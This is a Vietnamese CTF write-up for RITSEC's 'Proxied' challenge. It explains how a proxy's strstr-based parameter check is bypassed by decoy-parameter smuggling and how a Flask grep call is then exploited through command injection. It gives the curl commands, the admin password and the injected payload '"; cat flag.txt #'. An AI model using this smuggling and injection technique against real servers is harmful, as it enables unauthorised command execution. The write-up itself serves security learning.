# Write-up: RITSEC CTF - Proxied

## 1. Tổng quan
Thử thách cung cấp mã nguồn của một Web Server viết bằng Python (Flask) và một file dump mã nguồn C (từ Ghidra) của một Proxy server. Web Server chứa lỗ hổng Command Injection nhưng bị chặn bởi Proxy. Mục tiêu là vượt qua Proxy để khai thác Web Server và đọc flag.

## 2. Phân tích các thành phần

### Web Server (`webserver.py`)
*   **Lỗ hổng Command Injection:** Tại endpoint `/admin/readlog`, tham số `filter` được đưa trực tiếp vào hàm `check_output` chạy shell:
    ```python
    check_output(f'grep "{request.form["filter"]}" {LOGFILE} | tail -n 100', shell=True)
    ```
*   **Cơ chế xác thực:** Để truy cập `/admin/readlog`, ta cần `username` là `admin` và một `token` hợp lệ (lấy được sau khi `/login`).
*   **Điểm đặc biệt:** Các route của Flask không khai báo `methods=['POST']` nên mặc định chỉ nhận `GET`. Tuy nhiên, code lại sử dụng `request.form` để đọc dữ liệu từ Body của request. Đây là một cấu hình lạ: **Request GET có chứa Body.**

### Proxy Server (`ghidra_dump.c`)
Proxy đóng vai trò kiểm duyệt các giá trị "không hợp lệ" trong HTTP Body trước khi gửi tới Web Server.
*   **Hàm sơ hở `_get_value_from_body`:**
    ```c
    pcVar1 = _strstr(param_1, "\r\n\r\n"); // Tìm Body
    pcVar1 = _strstr(pcVar1 + 4, param_2); // Tìm tên tham số (ví dụ: "username")
    if (pcVar1 != (char *)0x0) {
        if (pcVar1[sVar2] == '=') { ... } // Kiểm tra dấu '=' ngay sau tên tham số
    }
    ```
*   **Lỗ hổng Parameter Smuggling:** Hàm `strstr` tìm kiếm sự xuất hiện **đầu tiên** của chuỗi con. Nếu ta gửi `xusername=guest&username=admin`, Proxy sẽ tìm thấy chữ "username" nằm bên trong "xusername", thấy dấu `=` đi kèm và coi giá trị của `username` là `guest` (giá trị an toàn). Tuy nhiên, khi đến Web Server (Flask), Flask sẽ phân tách và lấy giá trị của tham số `username` thực sự là `admin`.

## 3. Các bước khai thác

### Bước 1: Vượt Proxy để lấy Token Admin
Ta cần đăng nhập với user `admin` (password: `t0p5ecr3tp@ss`). Để Proxy không kiểm duyệt đúng giá trị `admin`, ta sử dụng kỹ thuật chèn tham số giả phía trước.

Sử dụng `curl` với phương thức `GET` nhưng có dữ liệu `-d` (Body):
```bash
curl -X GET https://proxied.ctf.ritsec.club/login \
     -d "xusername=guest&username=admin&password=t0p5ecr3tp@ss"
```
**Kết quả:** Nhận được token (ví dụ: `6d54033ffa1f025f`).

### Bước 2: Khai thác Command Injection đọc Flag
Tại endpoint `/admin/readlog`, ta cần truyền `username`, `token` và `filter`. Ta tiếp tục dùng chiêu "Smuggling" để giấu payload injection trong tham số `filter`.

**Payload cho `filter`:** `"; cat flag.txt #`
*   `"` : Để đóng dấu ngoặc kép của lệnh `grep`.
*   `;` : Để bắt đầu một lệnh mới trong Linux.
*   `cat flag.txt` : Lệnh đọc file flag.
*   `#` : Để biến phần còn lại của câu lệnh gốc thành comment.

**Câu lệnh thực thi:**
```bash
curl -X GET https://proxied.ctf.ritsec.club/admin/readlog \
     -d "xusername=guest&username=admin&token=6d54033ffa1f025f&xfilter=guest&filter=%22%3B%20cat%20flag.txt%20%23"
```

## 4. Kết quả
Server thực thi lệnh và trả về nội dung file flag:
**Flag:** `RS{BY0_smugg1e_exp1oit}`

## 5. Bài học rút ra
1.  **Ambiguous Parsing:** Khi hai thành phần (Proxy và Backend) phân tách dữ liệu khác nhau, lỗ hổng Smuggling sẽ xuất hiện.
2.  **Insecure Function:** Việc sử dụng các hàm tìm kiếm chuỗi đơn giản như `strstr` để thực hiện kiểm tra an ninh là rất nguy hiểm.
3.  **Command Injection:** Luôn luôn sanitize dữ liệu đầu vào trước khi đưa vào các hàm thực thi hệ thống.